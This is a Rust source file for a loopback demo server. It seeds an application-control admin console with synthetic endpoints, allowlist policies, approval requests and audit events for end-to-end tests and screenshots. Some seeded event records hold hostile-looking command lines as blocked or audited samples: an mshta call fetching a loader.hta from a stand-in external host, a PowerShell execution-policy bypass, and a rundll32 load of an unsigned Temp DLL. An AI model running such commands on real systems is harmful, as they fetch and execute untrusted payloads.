//! Ephemeral loopback demo server for browser E2E user-journey tests and
//! documentation screenshot capture.
//!
//! Seeds an in-memory [`MgmtState`] with synthetic fleet, policy, event,
//! approval, exception, message-template, and branding records and serves
//! [`palisade_server::console::full_admin_router`] on loopback.
//!
//! Environment variables:
//! - `PALISADE_DEMO_PORT`: TCP port on `127.0.0.1` (default `18443`).
//! - `PALISADE_DEMO_USER`: Super Admin username (default `alex.chen`).
//! - `PALISADE_DEMO_PASSWORD`: Super Admin password (>= 14 chars, required).
//! - `PALISADE_DEMO_TOKEN_FILE`: optional path (`0600`) to write an issued
//!   admin bearer token for API E2E assertions (never printed to stdout).

#![forbid(unsafe_code)]

use std::collections::{BTreeMap, BTreeSet};
use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::Arc;

use hyper::server::conn::http1;
use hyper_util::rt::TokioIo;
use hyper_util::service::TowerToHyperService;
use palisade_console::branding::BrandingConfig;
use palisade_policy::exceptions::register::{ExceptionKind, ExceptionStatus, RiskLevel};
use palisade_proto::approvals::governance::ApproverIdentity;
use palisade_proto::approvals::{
    ActorType, DecidedVia, RequestPriority, RequestStatus, RequestType, Resolution,
    TransitionActor, TransitionPermission,
};
use palisade_proto::events::{TenantId, Timestamp};
use palisade_proto::pki::SystemClock;
use palisade_server::console::full_admin_router;
use palisade_server::http::Peer;
use palisade_server::mgmt::MgmtState;
use palisade_server::mgmt::approvals::CreateApprovalInput;
use palisade_server::mgmt::auth::Argon2Params;
use palisade_server::mgmt::groups::{EnforcementMode, GroupKind, ManagedComputer, Platform};
use palisade_server::mgmt::m2_controls::PolicyExceptionRecord;
use palisade_server::mgmt::policy_lifecycle::{
    OverridePermission, PolicyDocument, PolicyRule, PolicyScopeLevel,
};
use palisade_server::mgmt::rbac::{BindingSource, RoleBinding, RoleScope, ScopeKind};
use palisade_server::mgmt::tenants::{Tenant, TenantKind, TenantSettings, TenantStatus};
use palisade_server::token::{CreateTokenRequest, MemoryTokenStore, TokenStore};
use serde_json::{Map, json};
use tower::ServiceExt as _;

#[tokio::main]
async fn main() -> Result<(), Box<dyn std::error::Error>> {
    let port: u16 = std::env::var("PALISADE_DEMO_PORT")
        .ok()
        .and_then(|v| v.parse().ok())
        .unwrap_or(18_443);
    let username = std::env::var("PALISADE_DEMO_USER").unwrap_or_else(|_| "alex.chen".to_owned());
    let password = std::env::var("PALISADE_DEMO_PASSWORD")
        .map_err(|_| "PALISADE_DEMO_PASSWORD must be set (>= 14 characters)")?;
    if password.chars().count() < 14 {
        return Err("PALISADE_DEMO_PASSWORD must be at least 14 characters".into());
    }
    let token_file = std::env::var("PALISADE_DEMO_TOKEN_FILE")
        .ok()
        .filter(|s| !s.is_empty())
        .map(PathBuf::from);

    let token_store = Arc::new(MemoryTokenStore::default());
    let state = MgmtState::new(
        Argon2Params::for_tests(),
        token_store.clone(),
        None,
        None,
        Arc::new(SystemClock),
    );

    let root_tid = state.root_tenant_id.to_string();
    let now = state.now_secs();

    seed_tenant_and_branding(&state, &root_tid, now);
    let user_id = seed_demo_admin(&state, &root_tid, &username, &password)?;
    let (ws_gid, dev_gid, _srv_gid, _audit_gid) = seed_groups_and_computers(&state, &root_tid)?;
    seed_policies(&state, &root_tid, &user_id, now)?;
    seed_approvals_and_exceptions(&state, &root_tid, &ws_gid, &dev_gid, &user_id, now);
    seed_events(&state, &root_tid, now);

    if let Some(path) = token_file {
        let rfc3339 = state.now_rfc3339();
        let with_micros = if let Some(prefix) = rfc3339.strip_suffix('Z') {
            if prefix.contains('.') {
                rfc3339
            } else {
                format!("{prefix}.000000Z")
            }
        } else {
            "2026-12-11T00:00:00.000000Z".to_owned()
        };
        let now_ts: Timestamp = with_micros
            .parse()
            .map_err(|e| format!("timestamp parse failed: {e}"))?;
        let issued = token_store.issue(
            CreateTokenRequest {
                tenant: TenantId(state.root_tenant_id),
                env: "lab".to_owned(),
                scopes: vec!["*".to_owned()],
                description: "Demo console E2E automation".to_owned(),
                created_by: username.clone(),
                expires_at: None,
            },
            now_ts,
        )?;
        write_private_file(&path, issued.token.expose().as_bytes())?;
    }

    let app = full_admin_router(state);
    let addr = SocketAddr::from(([127, 0, 0, 1], port));
    let listener = tokio::net::TcpListener::bind(addr).await?;
    let local_addr = listener.local_addr()?;

    // Non-secret readiness announcement for automation scripts.
    println!(
        "{}",
        json!({
            "ready": true,
            "url": format!("http://127.0.0.1:{}", local_addr.port()),
            "username": username,
        })
    );

    loop {
        tokio::select! {
            _ = tokio::signal::ctrl_c() => break,
            accepted = listener.accept() => {
                let (stream, peer) = accepted?;
                let router = app.clone();
                tokio::spawn(async move {
                    let svc = router.map_request(move |mut req: axum::http::Request<hyper::body::Incoming>| {
                        req.extensions_mut().insert(Peer(peer));
                        req
                    });
                    let io = TokioIo::new(stream);
                    let _ = http1::Builder::new()
                        .serve_connection(io, TowerToHyperService::new(svc))
                        .await;
                });
            }
        }
    }

    Ok(())
}

fn write_private_file(path: &std::path::Path, bytes: &[u8]) -> std::io::Result<()> {
    #[cfg(unix)]
    {
        use std::io::Write as _;
        use std::os::unix::fs::{OpenOptionsExt as _, PermissionsExt as _};
        let mut f = std::fs::OpenOptions::new()
            .create(true)
            .truncate(true)
            .write(true)
            .mode(0o600)
            .open(path)?;
        f.set_permissions(std::fs::Permissions::from_mode(0o600))?;
        f.write_all(bytes)?;
        f.flush()
    }
    #[cfg(not(unix))]
    {
        std::fs::write(path, bytes)
    }
}

fn seed_tenant_and_branding(state: &MgmtState, root_tid: &str, now: i64) {
    let settings = TenantSettings {
        data_label: "OFFICIAL".to_owned(),
        ..TenantSettings::default()
    };
    state.tenants.upsert_hydrated(Tenant {
        id: root_tid.to_owned(),
        parent_id: None,
        kind: TenantKind::Root,
        slug: "acme-lab".to_owned(),
        display_name: "Acme Security Lab".to_owned(),
        status: TenantStatus::Active,
        cloned_from_template: None,
        settings,
        revision: 1,
    });

    state.m2_controls.seed_defaults_for_tenant(root_tid, now);
    let mut branding = BrandingConfig {
        organisation_name: "Acme Security Lab".to_owned(),
        product_name: "Palisade".to_owned(),
        ..BrandingConfig::default()
    };
    branding.support.support_email = Some("secops@acme-lab.example".to_owned());
    branding.support.support_url = Some("https://helpdesk.acme-lab.example/app-control".to_owned());
    branding.support.support_hours = Some("Mon-Fri 08:00-18:00 AEST".to_owned());
    branding.login_banner.enabled = true;
    branding.login_banner.title = "Authorised Operators Only".to_owned();
    branding.login_banner.body =
        "All administrative actions and policy changes are hash-chained and audited.".to_owned();
    state.m2_controls.set_branding(root_tid, branding);
}

fn seed_demo_admin(
    state: &MgmtState,
    root_tid: &str,
    username: &str,
    password: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let uid = state.next_id();
    let user = state
        .auth
        .create_user(
            uid,
            root_tid.to_owned(),
            username.to_owned(),
            format!("{username}@acme-lab.example"),
            "Alex Chen".to_owned(),
            password,
            false,
            false,
        )
        .map_err(|e| format!("create_user failed: {e}"))?;
    let bid = state.next_id();
    state
        .rbac
        .grant_binding(
            RoleBinding {
                id: bid.to_string(),
                principal_id: user.id.clone(),
                role_id: "builtin:super_admin".to_owned(),
                scope: RoleScope {
                    tenant_id: root_tid.to_owned(),
                    scope_kind: ScopeKind::TenantAndDescendants,
                    group_ids: Vec::new(),
                    policy_ids: Vec::new(),
                    rule_group_ids: Vec::new(),
                },
                source: BindingSource::Manual,
                valid_from_secs: 0,
                valid_until_secs: None,
                granted_by: Some("bootstrap".to_owned()),
            },
            None,
        )
        .map_err(|e| format!("grant_binding failed: {e}"))?;
    Ok(user.id)
}

fn seed_groups_and_computers(
    state: &MgmtState,
    root_tid: &str,
) -> Result<(String, String, String, String), Box<dyn std::error::Error>> {
    let ws_group = state
        .groups
        .create_group(
            state.next_id(),
            root_tid.to_owned(),
            None,
            "Workstations — E8 ML2".to_owned(),
            "Corporate Windows 11 endpoints enforcing Essential Eight Maturity Level 2.".to_owned(),
            GroupKind::Dynamic,
            Platform::Windows,
            EnforcementMode::Enforce,
            Some("os.edition ~ \"Windows 11\"".to_owned()),
        )
        .map_err(|e| format!("create_group ws failed: {e}"))?;
    let dev_group = state
        .groups
        .create_group(
            state.next_id(),
            root_tid.to_owned(),
            Some(ws_group.id.clone()),
            "Developer Workstations".to_owned(),
            "Engineering laptops with scoped dev-folder exemptions and audited developer mode."
                .to_owned(),
            GroupKind::Static,
            Platform::Windows,
            EnforcementMode::Enforce,
            None,
        )
        .map_err(|e| format!("create_group dev failed: {e}"))?;
    let srv_group = state
        .groups
        .create_group(
            state.next_id(),
            root_tid.to_owned(),
            None,
            "Production Servers".to_owned(),
            "Windows Server 2025 application and edge servers in strict enforcement.".to_owned(),
            GroupKind::Static,
            Platform::Windows,
            EnforcementMode::Enforce,
            None,
        )
        .map_err(|e| format!("create_group srv failed: {e}"))?;
    let audit_group = state
        .groups
        .create_group(
            state.next_id(),
            root_tid.to_owned(),
            None,
            "Audit Pilot".to_owned(),
            "Newly onboarded finance endpoints collecting execution baselines.".to_owned(),
            GroupKind::Static,
            Platform::Windows,
            EnforcementMode::Audit,
            None,
        )
        .map_err(|e| format!("create_group audit failed: {e}"))?;

    type FleetSpec<'a> = (
        &'a str,
        &'a str,
        &'a str,
        &'a str,
        i64,
        &'a str,
        &'a str,
        EnforcementMode,
        &'a [&'a str],
    );
    let fleet: &[FleetSpec<'_>] = &[
        (
            "WS-ENG-014",
            &ws_group.id,
            "OU=Workstations,DC=acme,DC=example",
            "workstation",
            26100,
            "Windows 11 Enterprise 24H2",
            "10.42.10.14",
            EnforcementMode::Enforce,
            &["e8-ml2", "corporate"],
        ),
        (
            "WS-EXEC-005",
            &ws_group.id,
            "OU=Executive,DC=acme,DC=example",
            "workstation",
            26100,
            "Windows 11 Enterprise 24H2",
            "10.42.10.25",
            EnforcementMode::Enforce,
            &["e8-ml2", "vip"],
        ),
        (
            "WS-DEV-007",
            &dev_group.id,
            "OU=Engineering,DC=acme,DC=example",
            "workstation",
            26100,
            "Windows 11 Enterprise 24H2",
            "10.42.20.7",
            EnforcementMode::Enforce,
            &["developer", "dev-mode-eligible"],
        ),
        (
            "WS-DEV-011",
            &dev_group.id,
            "OU=Engineering,DC=acme,DC=example",
            "workstation",
            26100,
            "Windows 11 Enterprise 24H2",
            "10.42.20.11",
            EnforcementMode::Enforce,
            &["developer", "rust-toolchain"],
        ),
        (
            "SRV-EDGE-01",
            &srv_group.id,
            "OU=Servers,DC=acme,DC=example",
            "server",
            26100,
            "Windows Server 2025 Datacenter",
            "10.42.50.10",
            EnforcementMode::Enforce,
            &["internet-facing", "dmz", "e8-ml3"],
        ),
        (
            "SRV-APP-02",
            &srv_group.id,
            "OU=Servers,DC=acme,DC=example",
            "server",
            26100,
            "Windows Server 2025 Standard",
            "10.42.50.12",
            EnforcementMode::Enforce,
            &["tier-1", "e8-ml2"],
        ),
        (
            "DC-CORE-01",
            &srv_group.id,
            "OU=Domain Controllers,DC=acme,DC=example",
            "dc",
            26100,
            "Windows Server 2025 Datacenter",
            "10.42.50.2",
            EnforcementMode::Enforce,
            &["tier-0", "domain-controller"],
        ),
        (
            "WS-FIN-022",
            &audit_group.id,
            "OU=Finance,DC=acme,DC=example",
            "workstation",
            22631,
            "Windows 11 Enterprise 23H2",
            "10.42.30.22",
            EnforcementMode::Audit,
            &["pilot", "learning"],
        ),
    ];

    for (hostname, gid, ou, mtype, build, edition, ip, mode, tags) in fleet {
        let mut desired = BTreeMap::new();
        desired.insert("baseline".to_owned(), 3_i64);
        let mut applied = BTreeMap::new();
        applied.insert("baseline".to_owned(), 3_i64);
        state.groups.upsert_computer(ManagedComputer {
            id: state.next_id().to_string(),
            tenant_id: root_tid.to_owned(),
            primary_group_id: (*gid).to_owned(),
            additional_group_ids: Vec::new(),
            hostname: (*hostname).to_owned(),
            domain: "acme.example".to_owned(),
            ou: (*ou).to_owned(),
            machine_type: (*mtype).to_owned(),
            os_build: *build,
            os_edition: (*edition).to_owned(),
            agent_version: "0.1.0".to_owned(),
            ip_address: (*ip).to_owned(),
            tags: tags.iter().map(|t| (*t).to_owned()).collect(),
            assignment_locked: false,
            assignment_reason: "dynamic_rule".to_owned(),
            desired_revisions: desired,
            applied_revisions: applied,
            mode: *mode,
            disabled: false,
            hardware_uuid: None,
            hardware_serial: None,
            device: None,
        });
    }

    Ok((ws_group.id, dev_group.id, srv_group.id, audit_group.id))
}

fn seed_policies(
    state: &MgmtState,
    root_tid: &str,
    user_id: &str,
    now: i64,
) -> Result<(), Box<dyn std::error::Error>> {
    type RuleSpec<'a> = (&'a str, &'a str, &'a str, &'a str);
    type PolicySpec<'a> = (&'a str, &'a str, EnforcementMode, &'a [RuleSpec<'a>]);
    let specs: &[PolicySpec<'_>] = &[
        (
            "Essential Eight ML2 Baseline",
            "Default-deny application control for Windows 11 workstations with signed OS and approved business publishers.",
            EnforcementMode::Enforce,
            &[
                (
                    "Allow OS Platform signed binaries",
                    "publisher",
                    "allow",
                    "CN=OS Platform, O=Platform Vendor",
                ),
                (
                    "Block unsigned LOLBin script hosts",
                    "path",
                    "deny",
                    "C:\\Windows\\System32\\mshta.exe",
                ),
                (
                    "Allow signed enterprise browser",
                    "publisher",
                    "allow",
                    "CN=Google LLC, O=Google LLC",
                ),
            ],
        ),
        (
            "Developer Toolchain Exemptions",
            "Scoped per-user build-folder and verified toolchain rules for engineering laptops.",
            EnforcementMode::Enforce,
            &[
                (
                    "Allow signed Rust compiler toolchain",
                    "publisher",
                    "allow",
                    "CN=Rust Foundation",
                ),
                (
                    "Allow internal CI signing certificate",
                    "publisher",
                    "allow",
                    "CN=Acme Internal Build CA",
                ),
            ],
        ),
        (
            "Windows Server Hardening",
            "Strict allowlist for internet-facing servers and domain controllers (ISM-1490 / ML3).",
            EnforcementMode::Enforce,
            &[
                (
                    "Allow OS kernel and system binaries",
                    "path",
                    "allow",
                    "C:\\Windows\\System32\\*.exe",
                ),
                (
                    "Deny user-writable staging paths",
                    "path",
                    "deny",
                    "C:\\Users\\*\\AppData\\Local\\Temp\\*",
                ),
            ],
        ),
    ];

    for (name, desc, mode, rules_spec) in specs {
        let policy = state
            .policies
            .create_policy(
                state.next_id(),
                root_tid.to_owned(),
                (*name).to_owned(),
                (*desc).to_owned(),
                Platform::Windows,
                PolicyScopeLevel::Group,
                None,
                OverridePermission::None,
                false,
                1,
            )
            .map_err(|e| format!("create_policy failed: {e}"))?;
        let rules = rules_spec
            .iter()
            .map(|(rname, rtype, action, match_val)| PolicyRule {
                id: state.next_id().to_string(),
                name: (*rname).to_owned(),
                rule_type: (*rtype).to_owned(),
                action: (*action).to_owned(),
                match_value: (*match_val).to_owned(),
                enabled: true,
                owner: "secops@acme-lab.example".to_owned(),
                justification: "Baseline Essential Eight application control rule".to_owned(),
                ticket_ref: Some("CHG-1042".to_owned()),
                review_by: Some("2027-06-30".to_owned()),
                tags: vec!["e8-ml2".to_owned()],
            })
            .collect();
        let doc = PolicyDocument {
            mode: *mode,
            self_approval_enabled: false,
            rules,
            rule_group_ids: Vec::new(),
            settings: BTreeMap::new(),
        };
        state
            .policies
            .upsert_draft(
                state.next_id(),
                root_tid,
                &policy.id,
                user_id,
                doc,
                false,
                now - 3600,
            )
            .map_err(|e| format!("upsert_draft failed: {e}"))?;
        state
            .policies
            .publish_draft(
                state.next_id(),
                root_tid,
                &policy.id,
                user_id,
                "Initial signed baseline publication".to_owned(),
                Some("CHG-1042".to_owned()),
                "console".to_owned(),
                now - 1800,
            )
            .map_err(|e| format!("publish_draft failed: {e}"))?;
    }

    Ok(())
}

fn seed_approvals_and_exceptions(
    state: &MgmtState,
    root_tid: &str,
    ws_gid: &str,
    dev_gid: &str,
    user_id: &str,
    now: i64,
) {
    let approver = ApproverIdentity {
        actor_id: user_id.to_owned(),
        actor_type: Some(ActorType::User),
        user_sid: Some("alex.chen".to_owned()),
        user_upn: Some("alex.chen@acme-lab.example".to_owned()),
        email: Some("alex.chen@acme-lab.example".to_owned()),
        roles: BTreeSet::new(),
        token_scopes: BTreeSet::new(),
    };
    let mut perms = BTreeSet::new();
    perms.insert(TransitionPermission::Approve);
    perms.insert(TransitionPermission::Reject);
    let actor = TransitionActor {
        actor_type: ActorType::User,
        actor_id: user_id.to_owned(),
        channel: DecidedVia::Console,
        permissions: perms,
    };

    let requests = [
        (
            RequestType::Execute,
            RequestPriority::High,
            ws_gid,
            "WS-ENG-014",
            "S-1-5-21-1001-1104",
            "sam.patel@acme-lab.example",
            "Sam Patel",
            "tshark.exe",
            "C:\\Tools\\Wireshark\\tshark.exe",
            "4e8c9d2b5f6a7c8d9e0f1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d",
            Some("Wireshark Foundation"),
            "Need packet capture CLI to diagnose TLS handshake failure on staging API.",
            None,
        ),
        (
            RequestType::Install,
            RequestPriority::Normal,
            dev_gid,
            "WS-DEV-007",
            "S-1-5-21-1001-1108",
            "priya.nair@acme-lab.example",
            "Priya Nair",
            "ripgrep-14.1.0-x86_64.msi",
            "C:\\Users\\priya\\Downloads\\ripgrep-14.1.0-x86_64.msi",
            "8a1b2c3d4e5f60718293a4b5c6d7e8f90123456789abcdef0123456789abcdef",
            Some("Open Source Maintainer"),
            "CLI code search utility for local repository indexing.",
            None,
        ),
        (
            RequestType::Script,
            RequestPriority::Critical,
            ws_gid,
            "WS-EXEC-005",
            "S-1-5-21-1001-1112",
            "jordan.lee@acme-lab.example",
            "Jordan Lee",
            "Q4_Board_Export.ps1",
            "C:\\Users\\jordan\\Downloads\\Q4_Board_Export.ps1",
            "f0e1d2c3b4a5968778695a4b3c2d1e0ff0e1d2c3b4a5968778695a4b3c2d1e0f",
            None,
            "Unsigned PowerShell script downloaded from external accounting portal.",
            Some(RequestStatus::Rejected),
        ),
        (
            RequestType::Execute,
            RequestPriority::Normal,
            dev_gid,
            "WS-DEV-011",
            "S-1-5-21-1001-1115",
            "devon.brooks@acme-lab.example",
            "Devon Brooks",
            "cargo-nextest.exe",
            "C:\\Users\\devon\\.cargo\\bin\\cargo-nextest.exe",
            "11223344556677889900aabbccddeeff11223344556677889900aabbccddeeff",
            Some("Acme Internal Build CA"),
            "Parallel test runner signed by internal CI pipeline.",
            Some(RequestStatus::Approved),
        ),
    ];

    for (
        req_type,
        priority,
        gid,
        host,
        sid,
        upn,
        display,
        fname,
        fpath,
        sha,
        publisher,
        reason,
        final_status,
    ) in requests
    {
        let created = state.approvals.create_request(
            root_tid,
            state.next_id(),
            CreateApprovalInput {
                request_type: req_type,
                priority,
                computer_id: state.next_id().to_string(),
                computer_group_id: gid.to_owned(),
                hostname: host.to_owned(),
                requester_sid: sid.to_owned(),
                requester_upn: Some(upn.to_owned()),
                requester_display_name: Some(display.to_owned()),
                requester_email: Some(upn.to_owned()),
                file_name: fname.to_owned(),
                file_path: fpath.to_owned(),
                file_sha256: Some(sha.to_owned()),
                publisher: publisher.map(str::to_owned),
                reason: reason.to_owned(),
                rule_id: Some("default-deny".to_owned()),
                policy_id: Some("baseline".to_owned()),
                policy_version: Some(3),
                agent_version: Some("0.1.0".to_owned()),
            },
            now - 900,
        );
        if let Some(target_status) = final_status {
            let (resolution, note) = if target_status == RequestStatus::Approved {
                (
                    Some(Resolution::RuleHash),
                    "Verified internal CI signature and SHA-256.",
                )
            } else {
                (None, "Unsigned external script blocked per ISM-1490.")
            };
            let _ = state.approvals.apply_transition(
                root_tid,
                &created.id,
                &approver,
                &actor,
                target_status,
                None,
                resolution,
                Some(note.to_owned()),
                None,
                state.next_id().to_string(),
                now - 300,
                false,
            );
        }
    }

    state.m2_controls.insert_exception(PolicyExceptionRecord {
        id: state.next_id().to_string(),
        tenant_id: root_tid.to_owned(),
        kind: ExceptionKind::PathExclusion,
        object_ref: "C:\\Dev\\Builds\\*\\target\\*.exe".to_owned(),
        scope: json!({ "group": "Developer Workstations" }),
        justification: "Scoped ephemeral build output directory for Rust/C++ local compilation."
            .to_owned(),
        compensating_controls: vec![
            "Per-user ACL verified".to_owned(),
            "Mark-of-the-Web executables rejected".to_owned(),
            "12h ephemeral trust TTL".to_owned(),
        ],
        risk_before: RiskLevel::High,
        risk_after: RiskLevel::Low,
        caveats: Some("Auto-expires after 90 days unless re-attested.".to_owned()),
        owner_id: user_id.to_owned(),
        approved_by: Some(user_id.to_owned()),
        ticket_ref: Some("EXC-2026-014".to_owned()),
        created_at_unix_secs: now - 86_400 * 10,
        expires_at_unix_secs: Some(now + 86_400 * 80),
        next_review_at_unix_secs: now + 86_400 * 45,
        status: ExceptionStatus::Active,
        definition: json!({ "reject_motw": true, "ttl_hours": 12 }),
        compensating_control_details: Vec::new(),
        accepted_by: Some(user_id.to_owned()),
        accepted_at_unix_secs: Some(now - 86_400 * 10),
    });
}

fn seed_events(state: &MgmtState, root_tid: &str, now: i64) {
    type EventSpec<'a> = (
        &'a str,
        &'a str,
        &'a str,
        &'a str,
        &'a str,
        &'a str,
        &'a str,
        &'a str,
        &'a str,
        i64,
    );
    let rows: &[EventSpec<'_>] = &[
        (
            "WS-ENG-014",
            "ACME\\sam.patel",
            "block",
            "enforce",
            "C:\\Users\\sam\\Downloads\\invoice_viewer_unsigned.exe",
            "Unsigned",
            "explorer.exe",
            "default-deny",
            "\"C:\\Users\\sam\\Downloads\\invoice_viewer_unsigned.exe\" /silent",
            120,
        ),
        (
            "WS-EXEC-005",
            "ACME\\jordan.lee",
            "block",
            "enforce",
            "C:\\Windows\\System32\\mshta.exe",
            "OS Platform",
            "winword.exe",
            "deny-lolbin-mshta",
            "mshta.exe https://external-drop.example/loader.hta",
            340,
        ),
        (
            "WS-DEV-007",
            "ACME\\priya.nair",
            "allow",
            "enforce",
            "C:\\Users\\priya\\.rustup\\toolchains\\stable\\bin\\rustc.exe",
            "Rust Foundation",
            "cargo.exe",
            "allow-rust-foundation",
            "rustc.exe --crate-name palisade_policy --edition=2024",
            620,
        ),
        (
            "SRV-EDGE-01",
            "NT AUTHORITY\\NETWORK SERVICE",
            "allow",
            "enforce",
            "C:\\Program Files\\AcmeGateway\\gateway.exe",
            "Acme Internal Build CA",
            "services.exe",
            "allow-acme-ci-cert",
            "\"C:\\Program Files\\AcmeGateway\\gateway.exe\" --config prod.toml",
            980,
        ),
        (
            "WS-FIN-022",
            "ACME\\taylor.kim",
            "would_block",
            "audit",
            "C:\\Users\\taylor\\AppData\\Local\\Temp\\macro_helper.ps1",
            "Unsigned",
            "excel.exe",
            "audit-unsigned-ps1",
            "powershell.exe -ExecutionPolicy Bypass -File macro_helper.ps1",
            1_450,
        ),
        (
            "DC-CORE-01",
            "NT AUTHORITY\\SYSTEM",
            "allow",
            "enforce",
            "C:\\Windows\\System32\\lsass.exe",
            "OS Platform",
            "wininit.exe",
            "allow-os-platform",
            "C:\\Windows\\System32\\lsass.exe",
            2_100,
        ),
        (
            "WS-DEV-011",
            "ACME\\devon.brooks",
            "allow",
            "enforce",
            "C:\\Users\\devon\\.cargo\\bin\\cargo-nextest.exe",
            "Acme Internal Build CA",
            "pwsh.exe",
            "allow-acme-ci-cert",
            "cargo-nextest.exe run --workspace",
            3_600,
        ),
        (
            "SRV-APP-02",
            "ACME\\svc-deploy",
            "block",
            "enforce",
            "C:\\Temp\\unsigned_patch.dll",
            "Unsigned",
            "rundll32.exe",
            "deny-temp-dll",
            "rundll32.exe C:\\Temp\\unsigned_patch.dll,DllRegisterServer",
            5_400,
        ),
    ];

    for (idx, (computer, user, decision, mode, file, publisher, parent, rule, cmdline, age_secs)) in
        rows.iter().enumerate()
    {
        let occurred = jiff::Timestamp::from_second(now - age_secs)
            .map(|t| t.to_string())
            .unwrap_or_else(|_| state.now_rfc3339());
        let mut map = Map::new();
        map.insert("id".to_owned(), json!(state.next_id().to_string()));
        map.insert("occurred_at".to_owned(), json!(occurred));
        map.insert("computer".to_owned(), json!(computer));
        map.insert("user".to_owned(), json!(user));
        map.insert("decision".to_owned(), json!(decision));
        map.insert("mode".to_owned(), json!(mode));
        map.insert("file".to_owned(), json!(file));
        map.insert("publisher".to_owned(), json!(publisher));
        map.insert("parent".to_owned(), json!(parent));
        map.insert("rule".to_owned(), json!(rule));
        map.insert("policy_revision".to_owned(), json!(3));
        map.insert("command_line".to_owned(), json!(cmdline));
        map.insert(
            "sha256".to_owned(),
            json!(format!(
                "{:064x}",
                (idx + 1) as u128 * 0x9e37_79b9_7f4a_7c15
            )),
        );
        state.events.ingest(root_tid, map);
    }
}
